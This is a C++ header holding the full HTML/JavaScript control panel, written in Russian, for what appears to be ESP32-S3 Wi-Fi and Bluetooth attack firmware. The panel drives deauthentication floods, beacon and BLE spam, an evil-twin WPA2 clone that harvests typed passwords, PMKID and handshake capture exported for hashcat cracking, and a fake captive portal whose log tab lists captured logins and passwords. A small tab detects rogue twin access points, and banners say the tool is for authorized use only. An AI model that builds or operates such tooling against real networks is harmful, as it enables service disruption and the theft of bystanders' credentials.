// Single-page control panel (multi-tab), Russian UI. Served from flash; fully
// inline (no CDN) because the phone joins the ESP32's AP with no internet.
#pragma once
#include <Arduino.h>

const char INDEX_HTML[] PROGMEM = R"HTMLPAGE(
<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>Панель разведки</title>
<style>
  :root{--bg:#0a0e14;--panel:#121823;--line:#1f2a3a;--txt:#d6e1f0;--muted:#6b7a90;
    --accent:#2ee6a6;--blue:#3b82f6;--danger:#ff5d6c;--warn:#f5c451}
  *{box-sizing:border-box}
  body{margin:0;background:var(--bg);color:var(--txt);
    font:14px/1.45 ui-monospace,Menlo,Consolas,monospace}
  header{position:sticky;top:0;background:#0a0e14ee;backdrop-filter:blur(6px);
    border-bottom:1px solid var(--line);padding:10px 14px;z-index:20}
  h1{margin:0;font-size:15px;letter-spacing:1px}h1 b{color:var(--accent)}
  .sub{color:var(--muted);font-size:11px;margin-top:2px}
  .warn{background:#2a1a12;color:var(--warn);border:1px solid #4a3418;border-radius:7px;
    padding:6px 10px;font-size:11px;margin:8px 14px}
  nav{display:flex;gap:4px;padding:0 10px;overflow-x:auto;border-bottom:1px solid var(--line);
    position:sticky;top:48px;background:#0a0e14ee;z-index:19}
  nav button{background:none;border:0;color:var(--muted);padding:11px 12px;font:inherit;
    border-bottom:2px solid transparent;cursor:pointer;white-space:nowrap}
  nav button.on{color:var(--accent);border-bottom-color:var(--accent)}
  .wrap{padding:12px 14px;max-width:780px;margin:0 auto}
  .tab{display:none}.tab.on{display:block}
  .card{background:var(--panel);border:1px solid var(--line);border-radius:10px;
    padding:12px 13px;margin-bottom:12px}
  .card h3{margin:0 0 8px;font-size:13px;color:var(--txt);letter-spacing:.5px}
  .grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(110px,1fr));gap:8px}
  .stat .k{color:var(--muted);font-size:10px;text-transform:uppercase}
  .stat .v{font-size:15px;color:var(--accent);margin-top:2px;word-break:break-all}
  label{display:block;color:var(--muted);font-size:11px;margin:8px 0 3px}
  input,select,textarea{width:100%;background:#0a0e14;border:1px solid var(--line);
    color:var(--txt);border-radius:7px;padding:9px;font:inherit}
  textarea{resize:vertical;min-height:64px}
  .row{display:flex;gap:8px}.row>*{flex:1}
  button.act{background:var(--accent);color:#05221a;border:0;border-radius:7px;
    padding:10px;font-weight:700;cursor:pointer;margin-top:10px;width:100%}
  button.stop{background:var(--danger);color:#2a0a0e}
  button.sec{background:var(--panel);color:var(--txt);border:1px solid var(--line)}
  .status{font-size:12px;color:var(--muted);margin-top:8px;min-height:15px}
  .on-txt{color:var(--accent)}
  table{width:100%;border-collapse:collapse;font-size:12px;margin-top:8px}
  th,td{text-align:left;padding:6px 5px;border-bottom:1px solid var(--line)}
  th{color:var(--muted);font-size:10px;text-transform:uppercase}
  .mac{color:var(--muted);font-size:10px}
  .pill{display:inline-block;background:#0a0e14;border:1px solid var(--line);
    border-radius:20px;padding:2px 8px;margin:2px;font-size:11px}
  .s-hi{color:var(--accent)}.s-mid{color:var(--warn)}.s-lo{color:var(--danger)}
  footer{color:var(--muted);font-size:10px;text-align:center;padding:16px}
</style>
</head>
<body>
<header>
  <h1>РАЗВЕДКА<b>//</b>ПАНЕЛЬ</h1>
  <div class="sub" id="dev">подключение…</div>
</header>
<div class="warn">⚠ Только для авторизованного / лабораторного использования. Применяйте лишь к сетям и устройствам, которыми владеете или имеете разрешение тестировать.</div>

<nav id="nav">
  <button data-t="recon" class="on">РАЗВЕДКА</button>
  <button data-t="attack">АТАКА</button>
  <button data-t="twin">ДВОЙНИК</button>
  <button data-t="pmkid">PMKID</button>
  <button data-t="portal">ПОРТАЛ</button>
  <button data-t="ble">BLE</button>
  <button data-t="wids">ЗАЩИТА</button>
  <button data-t="logs">ЛОГИ</button>
</nav>

<div class="wrap">

  <!-- RECON -->
  <div class="tab on" id="t-recon">
    <div class="card"><h3>УСТРОЙСТВО</h3><div class="grid" id="stats"></div></div>
    <div class="card">
      <h3>СКАНЕР WI-FI</h3>
      <div class="row">
        <button class="act" id="scan">СКАН</button>
        <button class="act sec" id="auto">АВТО: ВЫКЛ</button>
      </div>
      <div class="status" id="scSt">простой</div>
      <table><thead><tr><th>SSID</th><th>КАН</th><th>ШИФР</th><th>СИГНАЛ</th></tr></thead>
      <tbody id="scRows"></tbody></table>
    </div>
  </div>

  <!-- ATTACK -->
  <div class="tab" id="t-attack">
    <div class="card">
      <h3>СПАМ МАЯКОВ (BEACON)</h3>
      <label>Поддельные SSID (по одному в строке)</label>
      <textarea id="bSsids">Free_WiFi
Starbucks
FBI_Van_7
pwned_01</textarea>
      <label>Длительность (сек, 0 = до остановки)</label><input id="bSecs" type="number" value="0">
      <div class="row"><button class="act" id="bStart">СТАРТ</button>
      <button class="act stop" id="bStop">СТОП</button></div>
      <div class="status" id="bSt"></div>
    </div>
    <div class="card">
      <h3>ДЕАУТЕНТИФИКАЦИЯ</h3>
      <label>Цель (из последнего скана)</label>
      <select id="dPick"><option value="">— выберите точку —</option></select>
      <div class="row">
        <div><label>BSSID</label><input id="dB" placeholder="AA:BB:CC:DD:EE:FF"></div>
        <div><label>Канал</label><input id="dC" type="number" value="1"></div>
      </div>
      <label>MAC клиента (пусто = все)</label><input id="dCl" placeholder="широковещательно">
      <label>Длительность (сек)</label><input id="dSecs" type="number" value="20">
      <div class="row"><button class="act" id="dStart">СТАРТ</button>
      <button class="act stop" id="dStop">СТОП</button></div>
      <div class="status" id="dSt"></div>
    </div>
    <div class="card">
      <h3>СНИФФЕР / МОНИТОР</h3>
      <div class="row">
        <div><label>Канал (0 = перебор)</label><input id="sfC" type="number" value="0"></div>
        <div><label>Длительность (сек)</label><input id="sfSecs" type="number" value="30"></div>
      </div>
      <div class="row"><button class="act" id="sfStart">СТАРТ</button>
      <button class="act stop" id="sfStop">СТОП</button></div>
      <div class="status" id="sfSt"></div>
      <div class="grid" id="sfStats" style="margin-top:8px"></div>
      <div id="sfProbe" style="margin-top:8px"></div>
    </div>
  </div>

  <!-- EVIL TWIN -->
  <div class="tab" id="t-twin">
    <div class="card">
      <h3>EVIL TWIN — одна кнопка</h3>
      <div class="warn" style="margin:0 0 8px">Деаутентификация реальной сети и захват её 4-стороннего
        <b>рукопожатия</b> (доказательство: проверяется кандидатом и взламывается офлайн по hc22000). Клон
        <b>WPA/WPA2</b> с тем же именем сети показывает обычное системное окно ввода пароля (не веб-страница)
        и сливается с реальной сетью в одну запись Wi-Fi. Оператор подключается к клону паролем ниже, управление
        на <b>http://192.168.4.1/panel</b>. Только авторизованные тесты.</div>
      <label>Цель (из последнего скана)</label>
      <select id="twPick"><option value="">— выберите точку —</option></select>
      <label>Имя сети (SSID) для клона</label><input id="twSsid" placeholder="Имя целевой сети">
      <div class="row">
        <div><label>BSSID</label><input id="twB" placeholder="AA:BB:CC:DD:EE:FF"></div>
        <div><label>Канал</label><input id="twC" type="number" value="1"></div>
      </div>
      <div class="row"><button class="act" id="twStart">ЗАПУСТИТЬ EVIL TWIN</button>
      <button class="act stop" id="twStop">СТОП</button></div>
      <div class="status" id="twSt"></div>
      <div class="grid" id="twStats" style="margin-top:8px"></div>
    </div>
    <div class="card">
      <h3>ДОКАЗАТЕЛЬСТВА</h3>
      <label>Проверить пароль по перехваченным рукопожатиям</label>
      <div class="row" style="align-items:flex-end">
        <input id="twVer" placeholder="пароль-кандидат">
        <button class="act" id="twVerB" style="margin:0;flex:0 0 130px">ПРОВЕРИТЬ</button>
      </div>
      <div class="row"><button class="act sec" id="twRef">ОБНОВИТЬ</button>
      <button class="act sec" id="twCsv">CSV</button>
      <button class="act sec" id="twHc">HC22000</button>
      <button class="act stop" id="twClr">ОЧИСТИТЬ</button></div>
      <div class="status" id="twEvSt"></div>
      <table><thead><tr><th>Время</th><th>MAC устройства</th><th>Пароль</th><th>Результат</th></tr></thead>
      <tbody id="twRows"></tbody></table>
    </div>
  </div>

  <!-- PMKID -->
  <div class="tab" id="t-pmkid">
    <div class="card">
      <h3>PMKID — захват без клиента</h3>
      <div class="warn" style="margin:0 0 8px">Многие точки выдают <b>PMKID</b> в первом кадре EAPOL при
        подключении, поэтому хватает <b>одного кадра от точки</b> — клиент и полное рукопожатие не нужны.
        Деаут ненадолго заставляет клиентов переподключиться, чтобы точка снова прислала M1; как только PMKID
        пойман, деаут останавливается сам. Хэш взламывается офлайн: <b>hashcat -m 22000</b>. Не все точки
        отдают PMKID. Только авторизованные тесты.</div>
      <label>Цель (из последнего скана)</label>
      <select id="pmPick"><option value="">— выберите точку —</option></select>
      <label>Имя сети (SSID)</label><input id="pmSsid" placeholder="Имя целевой сети">
      <div class="row">
        <div><label>BSSID</label><input id="pmB" placeholder="AA:BB:CC:DD:EE:FF"></div>
        <div><label>Канал</label><input id="pmC" type="number" value="1"></div>
      </div>
      <div class="row"><button class="act" id="pmStart">ЗАХВАТИТЬ PMKID</button>
      <button class="act stop" id="pmStop">СТОП</button>
      <button class="act sec" id="pmHc">HC22000</button></div>
      <div class="status" id="pmSt"></div>
      <div class="grid" id="pmStats" style="margin-top:8px"></div>
      <div class="status mac" id="pmHash" style="margin-top:6px;word-break:break-all"></div>
    </div>
  </div>

  <!-- PORTAL -->
  <div class="tab" id="t-portal">
    <div class="card">
      <h3>КАПТИВНЫЙ (ФЕЙК) ПОРТАЛ</h3>
      <div class="warn" style="margin:0 0 8px">Запуск портала переводит точку в <b>открытую</b> сеть с именем
        ниже. Переподключитесь к ней и управляйте на <b>http://192.168.4.1/panel</b>. Перехваченные
        данные появятся во вкладке ЛОГИ.</div>
      <label>SSID портала (открытый)</label><input id="pSsid" value="Free WiFi">
      <label>Шаблон</label>
      <select id="pTmpl"><option value="router">Вход в роутер</option>
      <option value="wifi">Доступ к Wi-Fi</option></select>
      <div class="row"><button class="act" id="pStart">СТАРТ</button>
      <button class="act stop" id="pStop">СТОП</button></div>
      <div class="status" id="pSt"></div>
    </div>
  </div>

  <!-- BLE -->
  <div class="tab" id="t-ble">
    <div class="card">
      <h3>СКАНЕР BLE</h3>
      <div class="row">
        <div><label>Длительность (сек)</label><input id="blSecs" type="number" value="10"></div>
        <div style="display:flex;align-items:flex-end"><button class="act" id="blScan" style="margin:0">СКАН</button></div>
      </div>
      <div class="status" id="blSt"></div>
      <table><thead><tr><th>Имя</th><th>MAC</th><th>RSSI</th></tr></thead>
      <tbody id="blRows"></tbody></table>
    </div>
    <div class="card">
      <h3>СПАМ BLE-МАЯКОВ</h3>
      <label>Длительность (сек, 0 = до остановки)</label><input id="bsSecs" type="number" value="0">
      <div class="row"><button class="act" id="bsStart">СТАРТ</button>
      <button class="act stop" id="bsStop">СТОП</button></div>
      <div class="status" id="bsSt"></div>
    </div>
  </div>

  <!-- WIDS / DEFENSE -->
  <div class="tab" id="t-wids">
    <div class="card">
      <h3>ЗАЩИТА — детектор двойников</h3>
      <div class="warn" style="margin:0 0 8px">Ищет <b>злые двойники</b> и подставные точки в эфире.
        Классический признак — одно <b>имя сети (SSID)</b> вещают несколько <b>BSSID</b>. Самое опасное —
        <b>открытая</b> точка с именем защищённой сети (так выглядит фейк-портал). Повтор того же имени с той
        же защитой — обычно легальный <b>mesh</b>, поэтому он помечается как инфо, а не тревога.</div>
      <div class="row"><button class="act" id="wScan">СКАНИРОВАТЬ ЭФИР</button></div>
      <div class="status" id="wSt">Нажмите «Сканировать эфир».</div>
      <div id="wList" style="margin-top:8px"></div>
    </div>
  </div>

  <!-- LOGS -->
  <div class="tab" id="t-logs">
    <div class="card">
      <h3>ПЕРЕХВАЧЕННЫЕ ДАННЫЕ</h3>
      <div class="row"><button class="act sec" id="lgRef">ОБНОВИТЬ</button>
      <button class="act stop" id="lgClr">ОЧИСТИТЬ</button></div>
      <div class="status" id="lgSt"></div>
      <table><thead><tr><th>Логин</th><th>Пароль</th><th>IP</th></tr></thead>
      <tbody id="lgRows"></tbody></table>
    </div>
  </div>

  <footer>ESP32-S3 Панель разведки · v0.8 · только авторизованное использование</footer>
</div>

<script>
const $=s=>document.querySelector(s), $$=s=>document.querySelectorAll(s);
const j=async u=>(await fetch(u)).json();
const qs=o=>Object.entries(o).map(([k,v])=>k+'='+encodeURIComponent(v)).join('&');
let lastScan=[];
const PH={capture:'захват',twin:'клон',finish:'готово',idle:'простой'};

// tabs
$$('#nav button').forEach(b=>b.onclick=()=>{
  $$('#nav button').forEach(x=>x.classList.remove('on'));
  $$('.tab').forEach(x=>x.classList.remove('on'));
  b.classList.add('on'); $('#t-'+b.dataset.t).classList.add('on');
});

// ---- device info ----
async function info(){try{const d=await j('/api/info');
  $('#dev').textContent=`${d.chip} · ${d.cores}я@${d.cpuMHz} · куча ${d.freeHeap/1024|0}КБ`;
  $('#stats').innerHTML=[['SSID',d.apSSID],['IP',d.apIP],['Клиентов',d.clients],
    ['PSRAM',d.psramMB+'М'],['Аптайм',d.uptime+'с'],['Прошивка',d.fw]]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');
}catch(e){}}

// ---- recon scan ----
const sig=r=>r>-60?'s-hi':r>-75?'s-mid':'s-lo';
let scanning=false,autoT=null;
async function scan(){if(scanning)return;scanning=true;
  $('#scSt').textContent='сканирование… (панель может ненадолго пропасть)';
  try{await j('/api/scan');}catch(e){}
  const deadline=Date.now()+15000;
  const poll=async()=>{
    let d=null; try{d=await j('/api/scan/results');}catch(e){}
    if(d&&d.status==='done'){lastScan=d.networks||[];renderScan();
      $('#scSt').textContent='сетей: '+d.count+' · '+new Date().toLocaleTimeString();
      scanning=false;return;}
    if(Date.now()<deadline)setTimeout(poll,700);
    else{$('#scSt').textContent='таймаут скана — повторите';scanning=false;}};
  setTimeout(poll,800);}
function renderScan(){const n=[...lastScan].sort((a,b)=>b.rssi-a.rssi);
  $('#scRows').innerHTML=n.map(x=>`<tr><td>${x.ssid||'<i>(скрытая)</i>'}<div class="mac">${x.bssid}</div></td>
    <td>${x.ch}</td><td>${x.enc}</td><td class="${sig(x.rssi)}">${x.rssi}</td></tr>`).join('');
  const opts='<option value="">— выберите точку —</option>'+
    n.map((x,i)=>`<option value="${i}">${(x.ssid||x.bssid)} (кан${x.ch})</option>`).join('');
  $('#dPick').innerHTML=opts; $('#twPick').innerHTML=opts; $('#pmPick').innerHTML=opts;
  window._pn=n;}
$('#scan').onclick=scan;
$('#auto').onclick=e=>{if(autoT){clearInterval(autoT);autoT=null;e.target.textContent='АВТО: ВЫКЛ';}
  else{e.target.textContent='АВТО: ВКЛ';scan();autoT=setInterval(scan,5000);}};
$('#dPick').onchange=e=>{const x=window._pn&&window._pn[e.target.value];
  if(x){$('#dB').value=x.bssid;$('#dC').value=x.ch;}};

// ---- attack ----
$('#bStart').onclick=async()=>{await j('/api/beacon/start?'+qs({ssids:$('#bSsids').value,secs:$('#bSecs').value}));atkStatus();};
$('#bStop').onclick=async()=>{await j('/api/beacon/stop');atkStatus();};
$('#dStart').onclick=async()=>{const r=await j('/api/deauth/start?'+qs({bssid:$('#dB').value,ch:$('#dC').value,client:$('#dCl').value,secs:$('#dSecs').value}));
  $('#dSt').textContent=r.ok?'деаут запущен':'ошибка: неверный BSSID';atkStatus();};
$('#dStop').onclick=async()=>{await j('/api/deauth/stop');atkStatus();};
$('#sfStart').onclick=async()=>{await j('/api/sniffer/start?'+qs({ch:$('#sfC').value,secs:$('#sfSecs').value}));};
$('#sfStop').onclick=async()=>{await j('/api/sniffer/stop');};
async function atkStatus(){try{const d=await j('/api/attack/status');
  $('#bSt').innerHTML=d.beacon?`<span class="on-txt">● вещание ${d.beaconN} SSID</span>`:'остановлено';
  $('#dSt').innerHTML=d.deauth?`<span class="on-txt">● деаут · ${d.deauthSent} кадров</span>`:'остановлено';}catch(e){}}
async function sfStatus(){if(!$('#t-attack').classList.contains('on'))return;
  try{const d=await j('/api/sniffer/stats');
  $('#sfSt').innerHTML=d.running?`<span class="on-txt">● сниффинг кан${d.channel||'перебор'}</span>`:'остановлено';
  $('#sfStats').innerHTML=[['упр.',d.mgmt],['данные',d.data],['контр.',d.ctrl],['маяки',d.beacon],['пробы',d.probe],['деаут',d.deauth]]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');
  $('#sfProbe').innerHTML='<div class="k" style="color:var(--muted);font-size:10px">PROBE SSID</div>'+
    (d.probeSsids||[]).map(s=>`<span class="pill">${s}</span>`).join('')+
    '<div class="k" style="color:var(--muted);font-size:10px;margin-top:6px">КЛИЕНТЫ</div>'+
    (d.clients||[]).map(s=>`<span class="pill mac">${s}</span>`).join('');}catch(e){}}

// ---- evil twin ----
$('#twPick').onchange=e=>{const x=window._pn&&window._pn[e.target.value];
  if(x){$('#twB').value=x.bssid;$('#twC').value=x.ch;$('#twSsid').value=x.ssid;}};
$('#twStart').onclick=async()=>{const r=await j('/api/eviltwin/start?'+qs({bssid:$('#twB').value,ssid:$('#twSsid').value,ch:$('#twC').value}));
  $('#twSt').innerHTML=r.ok?'<span class="on-txt">● запущено — WPA2-клон + деаут; подключитесь к клону паролем оператора, управление на /panel</span>':'ошибка: неверный BSSID / SSID / канал';};
$('#twStop').onclick=async()=>{await j('/api/eviltwin/stop');$('#twSt').textContent='остановлено';};
$('#twVerB').onclick=async()=>{const p=$('#twVer').value;if(!p){return;}
  const r=await j('/api/eviltwin/verify?'+qs({pass:p}));
  $('#twEvSt').textContent='проверка завершена · совпадений: '+r.correct;twEvidence();};
$('#twRef').onclick=twEvidence;
$('#twCsv').onclick=()=>{location.href='/api/eviltwin/evidence.csv';};
$('#twHc').onclick=()=>{location.href='/api/eviltwin/evidence.hc22000';};
$('#twClr').onclick=async()=>{if(confirm('Очистить доказательства?')){await j('/api/eviltwin/evidence/clear');twEvidence();}};
async function twPoll(){if(!$('#t-twin').classList.contains('on'))return;
  try{const d=await j('/api/eviltwin/status');
  $('#twStats').innerHTML=[['Фаза',PH[d.phase]||d.phase],['Жертв',d.victims],['Канал',d.ch],['Рукопожатие',d.handshake?'✓ есть':'—']]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');}catch(e){}
  twEvidence();}
async function twEvidence(){try{const d=await j('/api/eviltwin/evidence');
  $('#twEvSt').textContent='перехвачено паролей: '+d.count+(d.handshake?' · рукопожатие захвачено (можно проверить)':' · рукопожатие ещё не захвачено');
  const pr=r=>r==='correct'?'<span class="s-hi">✓ ВЕРНО</span>':r==='wrong'?'<span class="s-lo">✗ неверно</span>':r==='captured'?'<span class="s-mid">ожидает проверки</span>':'<span class="s-mid">? не проверено</span>';
  $('#twRows').innerHTML=(d.rows||[]).slice().reverse().map(x=>
    `<tr><td>${(x.t/1000|0)}с</td><td class="mac">${x.mac}</td><td class="mac">${(x.pass||'').replace(/</g,'&lt;')||'—'}</td><td>${pr(x.result)}</td></tr>`).join('');}catch(e){}}

// ---- pmkid ----
$('#pmPick').onchange=e=>{const x=window._pn&&window._pn[e.target.value];
  if(x){$('#pmB').value=x.bssid;$('#pmC').value=x.ch;$('#pmSsid').value=x.ssid;}};
$('#pmStart').onclick=async()=>{const r=await j('/api/pmkid/start?'+qs({bssid:$('#pmB').value,ssid:$('#pmSsid').value,ch:$('#pmC').value}));
  $('#pmSt').innerHTML=r.ok?'<span class="on-txt">● захват + деаут… ждём M1 от точки</span>':'ошибка: неверный BSSID / SSID / канал';};
$('#pmStop').onclick=async()=>{await j('/api/pmkid/stop');$('#pmSt').textContent='остановлено';};
$('#pmHc').onclick=()=>{location.href='/api/pmkid/export.hc22000';};
async function pmPoll(){if(!$('#t-pmkid').classList.contains('on'))return;
  try{const d=await j('/api/pmkid/status');
  $('#pmStats').innerHTML=[['Статус',d.running?(d.captured?'✓ пойман':'захват…'):'стоп'],['Канал',d.ch],
    ['M1 кадров',d.m1seen],['PMKID',d.captured?'✓':'—']]
    .map(([k,v])=>`<div class="stat"><div class="k">${k}</div><div class="v">${v}</div></div>`).join('');
  $('#pmHash').innerHTML=d.captured?('<b>PMKID:</b> '+d.pmkid+'<br><b>AP:</b> '+d.ap+' <b>STA:</b> '+d.sta+
    '<br>hashcat -m 22000 (нажмите HC22000 для экспорта)'):'';}catch(e){}}

// ---- portal ----
$('#pStart').onclick=async()=>{const r=await j('/api/portal/start?'+qs({ssid:$('#pSsid').value,tmpl:$('#pTmpl').value}));
  $('#pSt').innerHTML=r.ok?'<span class="on-txt">● портал запущен — переподключитесь к открытой сети, управление на /panel</span>':'ошибка';};
$('#pStop').onclick=async()=>{await j('/api/portal/stop');$('#pSt').textContent='остановлено';};

// ---- ble ----
$('#blScan').onclick=async()=>{try{await j('/api/ble/scan/start?'+qs({secs:$('#blSecs').value}));}catch(e){}
  $('#blSt').textContent='сканирование…';const dl=Date.now()+($('#blSecs').value*1000+8000);
  const poll=async()=>{let d=null;try{d=await j('/api/ble/scan/results');}catch(e){}
    if(d){$('#blRows').innerHTML=(d.devices||[]).sort((a,b)=>b.rssi-a.rssi).map(x=>
      `<tr><td>${x.name}</td><td class="mac">${x.mac}</td><td class="${sig(x.rssi)}">${x.rssi}</td></tr>`).join('');
      $('#blSt').textContent=(d.running?'сканирование… ':'готово · ')+d.count+' устройств';
      if(!d.running)return;}
    if(Date.now()<dl)setTimeout(poll,1000);};setTimeout(poll,1200);};
$('#bsStart').onclick=async()=>{await j('/api/ble/spam/start?'+qs({secs:$('#bsSecs').value}));bleStatus();};
$('#bsStop').onclick=async()=>{await j('/api/ble/spam/stop');bleStatus();};
async function bleStatus(){try{const d=await j('/api/ble/status');
  $('#bsSt').innerHTML=d.spam?`<span class="on-txt">● спам · ${d.spamSent} маяков</span>`:'остановлено';}catch(e){}}

// ---- logs ----
async function logs(){try{const d=await j('/api/portal/creds');
  $('#lgSt').textContent='перехвачено: '+d.count;
  $('#lgRows').innerHTML=(d.creds||[]).reverse().map(x=>
    `<tr><td>${x.user}</td><td>${x.pass}</td><td class="mac">${x.ip}</td></tr>`).join('');}catch(e){}}
$('#lgRef').onclick=logs;
$('#lgClr').onclick=async()=>{if(confirm('Очистить перехваченные данные?')){await j('/api/portal/clear');logs();}};

// ---- wids / defense ----
$('#wScan').onclick=async()=>{
  $('#wList').innerHTML='';$('#wSt').textContent='сканирование эфира…';
  try{await j('/api/scan');}catch(e){}
  const dl=Date.now()+16000;   // the scan briefly drops the softAP; allow the phone to re-join
  const poll=async()=>{let s=null;try{s=await j('/api/scan/results');}catch(e){}
    if(s&&s.status==='done')return widsRender();
    if(Date.now()<dl)setTimeout(poll,800);else $('#wSt').textContent='скан не завершился, повторите';};
  setTimeout(poll,1000);};
async function widsRender(){
  let d=null;try{d=await j('/api/wids');}catch(e){}
  if(!d||d.status!=='done'){$('#wSt').textContent='нет данных скана';return;}
  if(!d.alerts.length){$('#wSt').innerHTML='<span class="on-txt">✓ двойников не обнаружено</span> · просканировано '+d.scanned+' точек';$('#wList').innerHTML='';return;}
  const sv=['ИНФО','ВНИМАНИЕ','ТРЕВОГА'],col=['#6b7280','#d97706','#dc2626'];
  $('#wSt').textContent='просканировано '+d.scanned+' точек · совпадений: '+d.alerts.length;
  $('#wList').innerHTML=d.alerts.map(a=>{
    const rows=a.bssids.map(b=>`<tr><td class="mac">${b.bssid}</td><td>${b.enc}</td><td>${b.ch}</td><td class="${sig(b.rssi)}">${b.rssi}</td></tr>`).join('');
    const label=a.kind==='open-clone'?'открытый клон защищённой сети':'одно имя на нескольких BSSID (возможно mesh)';
    return `<div class="card" style="border-left:4px solid ${col[a.sev]};margin-top:8px">`+
      `<b style="color:${col[a.sev]}">${sv[a.sev]}</b> — <b>${a.ssid}</b><br><small>${label} · ${a.count} точек</small>`+
      `<table style="margin-top:6px"><thead><tr><th>BSSID</th><th>Защита</th><th>Кан</th><th>RSSI</th></tr></thead><tbody>${rows}</tbody></table></div>`;
  }).join('');}

// pollers
info();setInterval(info,4000);
setInterval(()=>{atkStatus();sfStatus();bleStatus();twPoll();pmPoll();},2000);
</script>
</body>
</html>
)HTMLPAGE";
